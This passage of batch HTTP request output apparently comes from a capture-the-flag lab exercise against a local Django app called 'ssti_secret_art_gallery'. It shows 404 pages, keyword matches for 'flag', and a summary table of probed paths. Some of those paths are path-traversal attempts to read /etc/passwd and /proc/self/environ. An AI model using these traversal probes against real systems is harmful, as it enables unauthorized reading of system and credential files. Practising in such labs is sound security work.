                                                        ^~~~~   
  45 |       </tr>
  46 |       
  47 |       <tr>


--- Request #14 ---
Path: /accounts/register/step1/../../../flag
Status: 404
Size: 3592 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 3592

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /accounts/register/step1/../../../flag</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/flag</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
                register/step1/
                [name='
... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /accounts/register/step1/../../../flag</title>
                                                                     ^~~~~      
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/flag</td>
                                           ^~~~~   
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
 144 |       </ol>
 145 |       <p>
 146 |         
 147 >           The current path, <code>accounts/register/step1/../../../flag</code>,
                                                                           ^~~~~      
 148 |         
 149 |         didn’t match any of these.
 150 |       </p>


--- Request #15 ---
Path: /ssti_secret_art_gallery/flag
Status: 404
Size: 2409 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 404 Not Found
Date: Fri, 04 Dec 2026 12:27:19 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Content-Length: 2409

<!DOCTYPE html>
<html lang="en">
<head>
  <meta http-equiv="content-type" content="text/html; charset=utf-8">
  <title>Page not found at /ssti_secret_art_gallery/flag</title>
  <meta name="robots" content="NONE,NOARCHIVE">
  <style type="text/css">
    html * { padding:0; margin:0; }
    body * { padding:10px 20px; }
    body * * { padding:0; }
    body { font:small sans-serif; background:#eee; color:#000; }
    body>div { border-bottom:1px solid #ddd; }
    h1 { font-weight:normal; margin-bottom:.4em; }
    h1 span { font-size:60%; color:#666; font-weight:normal; }
    table { border:none; border-collapse: collapse; width:100%; }
    td, th { vertical-align:top; padding:2px 3px; }
    th { width:12em; text-align:right; color:#666; padding-right:.5em; }
    #info { background:#f6f6f6; }
    #info ol { margin: 0.5em 4em; }
    #info ol li { font-family: monospace; }
    #summary { background: #ffc; }
    #explanation { background:#eee; border-bottom: 0px none; }
    pre.exception_value { font-family: sans-serif; color: #575757; font-size: 1.5em; margin: 10px 0 10px 0; }
  </style>
</head>
<body>
  <div id="summary">
    <h1>Page not found <span>(404)</span></h1>
    
    <table class="meta">
      <tr>
        <th>Request Method:</th>
        <td>GET</td>
      </tr>
      <tr>
        <th>Request URL:</th>
        <td>http://127.0.0.1:32831/ssti_secret_art_gallery/flag</td>
      </tr>
      
    </table>
  </div>
  <div id="info">
    
      <p>
      Using the URLconf defined in <code>ssti_secret_art_gallery.urls</code>,
      Django tried these URL patterns, in this order:
      </p>
      <ol>
        
          <li>
            
                accounts/
                
            
          </li>
        
          <li>

... (truncated)

Keyword Match [flag]:
  12 | <html lang="en">
  13 | <head>
  14 |   <meta http-equiv="content-type" content="text/html; charset=utf-8">
  15 >   <title>Page not found at /ssti_secret_art_gallery/flag</title>
                                                            ^~~~~      
  16 |   <meta name="robots" content="NONE,NOARCHIVE">
  17 |   <style type="text/css">
  18 |     html * { padding:0; margin:0; }


Keyword Match [flag]:
  44 |       </tr>
  45 |       <tr>
  46 |         <th>Request URL:</th>
  47 >         <td>http://127.0.0.1:32831/ssti_secret_art_gallery/flag</td>
                                                                   ^~~~~   
  48 |       </tr>
  49 |       
  50 |     </table>


Keyword Match [flag]:
  81 |       </ol>
  82 |       <p>
  83 |         
  84 >           The current path, <code>ssti_secret_art_gallery/flag</code>,
                                                                  ^~~~~      
  85 |         
  86 |         didn’t match any of these.
  87 |       </p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /flag.txt                                          404      2349      
[info] 4      /app/flag                                          404      2349      
[info] 1      /flag                                              404      2337      
[info] 5      /app/flag.txt                                      404      2361      
[info] 3      /flag/                                             404      2340      
[info] 10     /static/../../flag.txt                             500      59        
[info] 7      /home/flag.txt                                     404      2364      
[info] 6      /home/flag                                         404      2352      
[info] 8      /root/flag                                         404      2352      
[info] 9      /static/../flag                                    500      59        
[info] 11     /static/../../../etc/passwd                        500      59        
[info] 12     /static/../../../../proc/self/environ              500      59        
[info] 13     /static/....//flag                                 404      0         
[info] 14     /accounts/register/step1/../../../flag             404      3592      
[info] 15     /ssti_secret_art_gallery/flag                      404      2409      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
